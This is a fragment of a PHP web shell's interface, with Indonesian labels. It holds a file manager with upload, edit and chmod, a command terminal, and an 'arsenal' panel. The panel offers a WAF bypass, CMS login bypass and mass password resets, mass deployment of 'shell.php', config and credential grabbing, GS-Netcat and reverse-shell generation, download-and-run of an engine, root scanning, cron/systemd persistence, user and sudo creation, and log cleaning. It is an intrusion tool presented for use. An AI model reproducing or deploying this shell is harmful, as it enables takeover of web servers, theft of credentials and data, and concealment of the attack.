                <svg viewBox="0 0 24 24"><path d="M19.14,12.94c0.04-0.3,0.06-0.61,0.06-0.94c0-0.32-0.02-0.64-0.06-0.94l2.03-1.58c0.18-0.14,0.23-0.41,0.12-0.61 l-1.92-3.32c-0.12-0.22-0.37-0.29-0.59-0.22l-2.39,0.96c-0.5-0.38-1.03-0.7-1.62-0.94L14.4,2.81c-0.04-0.24-0.24-0.41-0.48-0.41 h-3.84c-0.24,0-0.43,0.17-0.47,0.41L9.25,5.35C8.66,5.59,8.12,5.92,7.63,6.29L5.24,5.33c-0.22-0.08-0.47,0-0.59,0.22L2.73,8.87 C2.62,9.08,2.66,9.34,2.86,9.48l2.03,1.58C4.84,11.36,4.8,11.69,4.8,12s0.02,0.64,0.06,0.94l-2.03,1.58 c-0.18,0.14-0.23,0.41-0.12,0.61l1.92,3.32c0.12,0.22,0.37,0.29,0.59,0.22l2.39-0.96c0.5,0.38,1.03,0.7,1.62,0.94l0.36,2.54 c0.05,0.24,0.24,0.41,0.48,0.41h3.84c0.24,0,0.44-0.17,0.47-0.41l0.36-2.54c0.59-0.24,1.13-0.56,1.62-0.94l2.39,0.96 c0.22,0.08,0.47,0,0.59-0.22l1.92-3.32c0.12-0.22,0.07-0.49-0.12-0.61L19.14,12.94z M12,15.6c-1.98,0-3.6-1.62-3.6-3.6 s1.62-3.6,3.6-3.6s3.6,1.62,3.6,3.6S13.98,15.6,12,15.6z"/></svg> FIRMWARE
            </a>
        </div>

        <?php if (!empty($fm_msg)): ?><div class="msg"><?= htmlspecialchars($fm_msg) ?></div><?php endif; ?>

        <!-- ================= HOME SECTION (FILE MANAGER) ================= -->
        <div id="section-home" class="section <?= !isset($_POST['cmd_terminal']) && !isset($_GET['firmware']) ? 'active' : '' ?>">
            <!-- UPLOAD BAR -->
            <form method="post" enctype="multipart/form-data" class="upload-bar">
                <input type="file" name="up">
                <button type="submit">UPLOAD</button>
            </form>

            <div class="fm-container">
                <!-- BREADCRUMB -->
                <div class="breadcrumb">
                    <?php
                    $parts = explode('/', trim(str_replace('\\', '/', $dir), '/'));
                    $path_accum = '';
                    if ($dir[0] === '/') { echo '<a href="?p='.$pass.'&d=/">/ ROOT</a> <span>›</span> '; $path_accum = '/'; }
                    foreach ($parts as $p) {
                        if ($p === '') continue;
                        $path_accum = rtrim($path_accum, '/') . '/' . $p;
                        $current_url = "?p=$pass&d=" . urlencode($path_accum);
                        if ($path_accum === $dir) {
                            echo "<span style='color:var(--magenta); padding:4px;'>$p</span>";
                        } else {
                            echo "<a href='$current_url'>$p</a> <span>›</span> ";
                        }
                    }
                    ?>
                </div>

                <table class="fm-table">
                    <thead>
                        <tr>
                            <th>Name</th>
                            <th>Owner:Group</th>
                            <th>Size</th>
                            <th>Actions</th>
                        </tr>
                    </thead>
                    <tbody>
                        <?php if($dir !== '/'): ?>
                        <tr>
                            <td><a href="?p=<?= $pass ?>&d=<?= urlencode(dirname($dir)) ?>" class="file-link">📁 .. (Parent)</a></td>
                            <td class="perm-green">-</td>
                            <td>-</td>
                            <td></td>
                        </tr>
                        <?php endif; ?>
                        <?php
                        if ($handle = opendir($dir)) {
                            while (false !== ($file = readdir($handle))) {
                                if ($file == '.' || $file == '..') continue;
                                $path = $dir . '/' . $file;
                                
                                $owner = function_exists('posix_getpwuid') ? @posix_getpwuid(fileowner($path))['name'] : fileowner($path);
                                $group = function_exists('posix_getgrgid') ? @posix_getgrgid(filegroup($path))['name'] : filegroup($path);
                                $owner_str = ($owner ?: '?') . ':' . ($group ?: '?');

                                $is_writable = is_writable($path);
                                $is_root = ($owner === 'root' || $owner === 0);
                                $perm_class = ($is_writable && !$is_root) ? 'perm-green' : 'perm-red';
                                
                                $size = is_dir($path) ? '-' : number_format(filesize($path));
                                $icon = is_dir($path) ? '📁' : '📄';
                                $url = is_dir($path) ? "?p=$pass&d=".urlencode($path) : "#";
                                
                                $act_edit = "?p=$pass&d=".urlencode($dir)."&act=edit&f=".urlencode($file);
                                $act_ren = "javascript:openRename('".htmlspecialchars($file)."')";
                                $act_del = "?p=$pass&d=".urlencode($dir)."&act=del&f=".urlencode($file);
                                $act_zip = "?p=$pass&d=".urlencode($dir)."&act=zip&f=".urlencode($file);
                                $act_unzip = "?p=$pass&d=".urlencode($dir)."&act=unzip&f=".urlencode($file);
                                $act_chmod = "javascript:openChmod('".htmlspecialchars($file)."')";
                                
                                echo "<tr>";
                                echo "<td><a href='$url' class='file-link'>$icon $file</a></td>";
                                echo "<td><span class='$perm_class'>$owner_str</span></td>";
                                echo "<td>$size</td>";
                                echo "<td><div class='actions'>";
                                if(!is_dir($path)) echo "<a href='$act_edit' class='btn-act'>Edit</a>";
                                echo "<button class='btn-act' onclick=\"$act_ren\">Rename</button>";
                                echo "<a href='$act_del' class='btn-act del' onclick=\"return confirm('Hapus file ini?')\">Del</a>";
                                if(!is_dir($path) && pathinfo($file, PATHINFO_EXTENSION) !== 'zip') echo "<a href='$act_zip' class='btn-act'>Zip</a>";
                                if(pathinfo($file, PATHINFO_EXTENSION) === 'zip') echo "<a href='$act_unzip' class='btn-act'>Unzip</a>";
                                echo "<button class='btn-act' onclick=\"$act_chmod\">Chmod</button>";
                                echo "</div></td>";
                                echo "</tr>";
                            }
                            closedir($handle);
                        }
                        ?>
                    </tbody>
                </table>
            </div>
        </div>

        <!-- ================= TERMINAL SECTION ================= -->
        <div id="section-terminal" class="section <?= isset($_POST['cmd_terminal']) ? 'active' : '' ?>">
            <div class="term-wrap">
                <div class="term-header">
                    <span>root@ultimate:~#</span>
                    <span><?= htmlspecialchars($dir) ?></span>
                </div>
                <div class="term-body" id="term-body">
<?php if(!empty($engine_out)): ?>
<?= htmlspecialchars($engine_out) ?>
<?php else: ?>
[+] SYSTEM READY.
[+] Directory: <?= htmlspecialchars($dir) ?>
[+] Awaiting command...

<?php endif; ?>
                </div>
                <form method="post" class="term-input-area">
                    <span class="term-prompt">root@ultimate:~#</span>
                    <input type="text" name="cmd_terminal" class="term-input" placeholder="Enter command..." autocomplete="off" autofocus>
                </form>
            </div>
        </div>

        <!-- ================= FIRMWARE SECTION (ARSENAL) ================= -->
        <div id="section-firmware" class="section <?= isset($_GET['firmware']) ? 'active' : '' ?>">
            <div class="section-title">Ultimate Arsenal Modules</div>
            
            <!-- STEALTH MODE TRIGGER -->
            <div class="card" style="margin-bottom: 20px; border-color: var(--magenta);">
                <h3 style="color: var(--magenta);">STEALTH MODE (WAF Bypass)</h3>
                <form method="post">
                    <p style="font-size: 0.8rem; color: var(--text); margin-top:0;">Menyuntikkan header spoofing, mematikan X-Powered-By, dan membuat .htaccess bypass untuk Apache/Nginx/LiteSpeed.</p>
                    <button type="submit" name="activate_stealth" style="background: linear-gradient(90deg, var(--magenta), var(--cyan));">ACTIVATE STEALTH</button>
                </form>
            </div>

            <div class="grid">
                <!-- 01 -->
                <div class="card">
                    <h3>01. WP Bypass</h3>
                    <a href="?p=<?= $pass ?>&wp=1"><button>Auto Login WP</button></a>
                </div>
                <!-- 02 -->
                <div class="card">
                    <h3>02. Joomla Reset</h3>
                    <form method="post">
                        <input type="text" name="joomla_pass" placeholder="New Password (default: HxN2026!)">
                        <button type="submit" name="joomla_go">MASS RESET</button>
                    </form>
                </div>
                <!-- 03 -->
                <div class="card">
                    <h3>03. Mass Deploy</h3>
                    <form method="post" enctype="multipart/form-data">
                        <input type="text" name="mass_root" value="<?= htmlspecialchars(dirname($dir)) ?>" placeholder="Root Folder">
                        <input type="text" name="mass_name" value="shell.php" placeholder="Filename">
                        <input type="file" name="mass_upload">
                        <button type="submit" name="mass_go">DEPLOY</button>
                    </form>
                </div>
                <!-- 04 -->
                <div class="card">
                    <h3>04. Symlink</h3>
                    <form method="post">
                        <select name="symlink_action">
                            <option value="basic">Basic Link</option>
                            <option value="root">Sym Root (.htaccess)</option>
                            <option value="config">Config Grabber</option>
                            <option value="manual_exec">Manual Exec</option>
                            <option value="cleanup">Cleanup</option>
                        </select>
                        <input type="text" name="sym_target" value="/" placeholder="Target Path">
                        <input type="text" name="sym_name" value="sym" placeholder="Link Name">
                        <button type="submit">CREATE</button>
                    </form>
                </div>
                <!-- 05 -->
                <div class="card">
                    <h3>05. GS-Netcat</h3>
                    <form method="post">
                        <select name="gs_action"><option value="connect">Connect</option><option value="listener">Listener</option><option value="persist">Persist</option></select>
                        <input type="text" name="gs_secret" placeholder="Secret Key">
                        <button type="submit" name="gs_go">RUN</button>
                    </form>
                </div>
                <!-- 06 -->
                <div class="card">
                    <h3>06. Auto Root</h3>
                    <form method="post"><button type="submit" name="root_scan">SCAN FOR ROOT</button></form>
                </div>
                <!-- 07 -->
                <div class="card">
                    <h3>07. ELV Engine</h3>
                    <form method="post">
                        <select name="elvpy_mode"><option value="-a">Auto</option><option value="-s">Scan</option></select>
                        <button type="submit" name="elvpy_go">DOWNLOAD & RUN</button>
                    </form>
                </div>
                <!-- 08 -->
                <div class="card">
                    <h3>08. Read Domain</h3>
                    <form method="post"><button type="submit" name="domain_scan">SCAN DOMAINS</button></form>
                </div>
                <!-- 09 -->
                <div class="card">
                    <h3>09. DB Manager</h3>
                    <form method="post"><button type="submit" name="db_manager">CONNECT DB</button></form>
                </div>
                <!-- 10 -->
                <div class="card">
                    <h3>10. Revshell Gen</h3>
                    <form method="post">
                        <input type="text" name="rs_ip" placeholder="Your IP">
                        <input type="text" name="rs_port" placeholder="Port" value="4444">
                        <select name="rs_type"><option value="">All</option><option value="bash">Bash</option><option value="python3">Python3</option><option value="nc_mkfifo">nc mkfifo</option></select>
                        <button type="submit" name="revshell_gen">GEN</button>
                    </form>
                </div>
                <!-- 11 -->
                <div class="card">
                    <h3>11. Cred Hunter</h3>
                    <form method="post"><button type="submit" name="cred_hunt">HUNT</button></form>
                </div>
                <!-- 12 -->
                <div class="card">
                    <h3>12. Persistence</h3>
                    <form method="post">
                        <select name="persist_method"><option value="cron">Cron</option><option value="bashrc">.bashrc</option><option value="systemd">Systemd</option></select>
                        <input type="text" name="persist_payload" value="id" placeholder="Payload Command">
                        <button type="submit" name="persist_go">INJECT</button>
                    </form>
                </div>
                <!-- 13 -->
                <div class="card">
                    <h3>13. Log Cleaner</h3>
                    <form method="post"><button type="submit" name="log_clean">CLEAN LOGS</button></form>
                </div>
                <!-- 14 -->
                <div class="card">
                    <h3>14. Port Scanner</h3>
                    <form method="post">
                        <input type="text" name="ps_network" value="127.0.0.1" placeholder="IP/Host">
                        <input type="text" name="ps_ports" value="22,80,443,3306" placeholder="Ports (21-25)">
                        <button type="submit" name="portscan_go">SCAN</button>
                    </form>
                </div>
                <!-- 15 -->
                <div class="card">
                    <h3>15. Admin Finder</h3>
                    <form method="post">
                        <input type="text" name="af_url" value="http://<?= $_SERVER['HTTP_HOST'] ?>" placeholder="Base URL">
                        <textarea name="af_paths" rows="2">admin/
administrator/
wp-admin/</textarea>
                        <button type="submit" name="adminfind_go">SCAN</button>
                    </form>
                </div>
                <!-- 16 -->
                <div class="card">
                    <h3>16. Payload Gen</h3>
                    <form method="post">
                        <select name="pl_type"><option value="php_mini">PHP Mini</option><option value="php_b64">PHP B64</option><option value="php_upload">PHP Upload</option></select>
                        <button type="submit" name="payload_gen">GEN</button>
                    </form>
                </div>
                <!-- 17 -->
                <div class="card">
                    <h3>17. File Search</h3>
                    <form method="post">
                        <input type="text" name="fs_path" value="/var/www" placeholder="Path">
                        <input type="text" name="fs_pattern" value="*.php" placeholder="Pattern">
                        <select name="fs_mode"><option value="name">Name</option><option value="content">Content</option><option value="interesting">Interesting</option></select>
                        <button type="submit" name="filesearch_go">SEARCH</button>
                    </form>
                </div>
                <!-- 18 -->
                <div class="card">
                    <h3>18. DB Dump</h3>
                    <form method="post"><button type="submit" name="dbdump_go">DUMP DB</button></form>
                </div>
                <!-- 19 -->
                <div class="card">
                    <h3>19. Encoder</h3>
                    <form method="post">
                        <input type="text" name="enc_input" placeholder="Text...">
                        <button type="submit" name="encode_go">ENCODE</button>
                    </form>
                </div>
                <!-- 20 -->
                <div class="card">
                    <h3>20. Process Mgr</h3>
                    <form method="post">
                        <input type="text" name="kill_pid" placeholder="PID to Kill (optional)">
                        <button type="submit" name="proc_go">CHECK</button>
                    </form>
                </div>
                <!-- 21 -->
                <div class="card">
                    <h3>21. Net Tools</h3>
                    <form method="post">
                        <select name="net_cmd"><option value="ifconfig">ifconfig</option><option value="netstat">netstat</option><option value="arp">arp</option><option value="dns">dns</option></select>
                        <button type="submit" name="net_go">RUN</button>
                    </form>
                </div>
                <!-- 22 -->
                <div class="card">
                    <h3>22. User Mgr</h3>
                    <form method="post">
                        <select name="user_act"><option value="list">List</option><option value="add">Add</option><option value="sudo">Sudo</option></select>
                        <input type="text" name="new_user" placeholder="New Username">
                        <input type="text" name="new_pass" placeholder="New Password">
                        <button type="submit" name="user_go">EXECUTE</button>
                    </form>
                </div>
                <!-- 23 -->
                <div class="card">
                    <h3>23. WAF Detect</h3>
                    <form method="post">
                        <input type="text" name="waf_url" value="http://<?= $_SERVER['HTTP_HOST'] ?>" placeholder="URL">
                        <button type="submit" name="waf_go">SCAN</button>
                    </form>
                </div>
                <!-- 24 -->
                <div class="card">
                    <h3>24. Auto Backup</h3>
                    <form method="post">
                        <input type="text" name="bk_target" value="<?= htmlspecialchars($dir) ?>" placeholder="Target Path">
                        <button type="submit" name="backup_go">BACKUP</button>
                    </form>
                </div>
                <!-- 25 -->
                <div class="card">
                    <h3>25. ELV Manager</h3>
                    <form method="post">
                        <input type="text" name="elvmgr_root" value="<?= htmlspecialchars($_SERVER['DOCUMENT_ROOT'] ?? '') ?>" placeholder="Root">
                        <button type="submit" name="elvmgr_go">DEPLOY</button>
                    </form>
                </div>
                <!-- 26 -->
                <div class="card">
                    <h3>26. WP Plugin Auto</h3>
                    <form method="post">
                        <input type="text" name="wpplugin_url" value="http://<?= $_SERVER['HTTP_HOST'] ?>" placeholder="WP URL">
                        <input type="text" name="wpplugin_user" value="admin" placeholder="Admin User">
                        <input type="text" name="wpplugin_pass" value="HxN2026!" placeholder="New Pass">
                        <button type="submit" name="wpplugin_go">AUTO UPLOAD</button>
                    </form>
                </div>
                <!-- 27 -->
                <div class="card">
                    <h3>27. cPanel Reset</h3>
                    <form method="post">
                        <input type="text" name="cpanel_target" value="<?= $_SERVER['HTTP_HOST'] ?>" placeholder="Target Host">
                        <input type="text" name="cpanel_port" value="2083" placeholder="Port (2083/2087)">
                        <button type="submit" name="cpanel_hash_go">RESET HASH</button>
                    </form>
                </div>
            </div>
        </div>
    </div>
</div>

<!-- MODAL EDIT FILE -->
<div class="modal" id="modal-edit">
    <div class="modal-content">
        <h3>Edit File: <span id="edit-filename"></span></h3>
        <form method="post" id="edit-form">
            <textarea name="content" id="edit-content"></textarea>
            <div style="text-align:right; margin-top:15px;">
                <button type="button" onclick="closeModal('modal-edit')" style="background:#334155; color:#fff; margin-right:10px;">CANCEL</button>
                <button type="submit">SAVE</button>
            </div>
        </form>
    </div>
</div>

<!-- MODAL RENAME -->
<div class="modal" id="modal-rename">
    <div class="modal-content">
        <h3>Rename File</h3>
        <form method="post" id="rename-form">
            <input type="text" name="newname" id="rename-input">
            <div style="text-align:right; margin-top:15px;">
                <button type="button" onclick="closeModal('modal-rename')" style="background:#334155; color:#fff; margin-right:10px;">CANCEL</button>
                <button type="submit">RENAME</button>
            </div>
        </form>
    </div>
</div>

<!-- MODAL CHMOD -->
<div class="modal" id="modal-chmod">
    <div class="modal-content">
        <h3>Change Chmod</h3>
        <form method="post" id="chmod-form">
            <input type="text" name="mode" id="chmod-input" placeholder="e.g. 0755, 0644">
            <div style="text-align:right; margin-top:15px;">
                <button type="button" onclick="closeModal('modal-chmod')" style="background:#334155; color:#fff; margin-right:10px;">CANCEL</button>
                <button type="submit">APPLY</button>
            </div>
        </form>
    </div>
</div>

<script>
    // Tab Switcher Logic
    function switchTab(tabId, btnElement) {
        document.querySelectorAll('.section').forEach(sec => sec.classList.remove('active'));
        document.querySelectorAll('.nav-btn').forEach(btn => btn.classList.remove('active'));
        
        document.getElementById('section-' + tabId).classList.add('active');
        btnElement.classList.add('active');
    }

    // Auto-scroll terminal
    var term = document.getElementById("term-body");
    if(term) term.scrollTop = term.scrollHeight;

    // Modal handlers
    function openModal(id) { document.getElementById(id).classList.add('active'); }
    function closeModal(id) { document.getElementById(id).classList.remove('active'); }

    function openRename(filename) {
        document.getElementById('rename-input').value = filename;
        document.getElementById('rename-form').action = "?p=<?= $pass ?>&d=<?= urlencode($dir) ?>&act=rename&f=" + encodeURIComponent(filename);
        openModal('modal-rename');
    }

    function openChmod(filename) {
        document.getElementById('chmod-input').value = "0755";
        document.getElementById('chmod-form').action = "?p=<?= $pass ?>&d=<?= urlencode($dir) ?>&act=chmod&f=" + encodeURIComponent(filename);
        openModal('modal-chmod');
    }

    // Override Edit link to open modal via AJAX
    <?php if (isset($_GET['act']) && $_GET['act'] === 'edit' && isset($_GET['f'])): ?>
    document.addEventListener("DOMContentLoaded", function() {
        var content = <?= json_encode(file_get_contents($dir . '/' . safeName($_GET['f']))) ?>;
        document.getElementById('edit-filename').innerText = "<?= htmlspecialchars($_GET['f']) ?>";
        document.getElementById('edit-content').value = content;
        document.getElementById('edit-form').action = "<?= $_SERVER['REQUEST_URI'] ?>";
        openModal('modal-edit');
    });
    <?php endif; ?>
</script>

</body>
</html>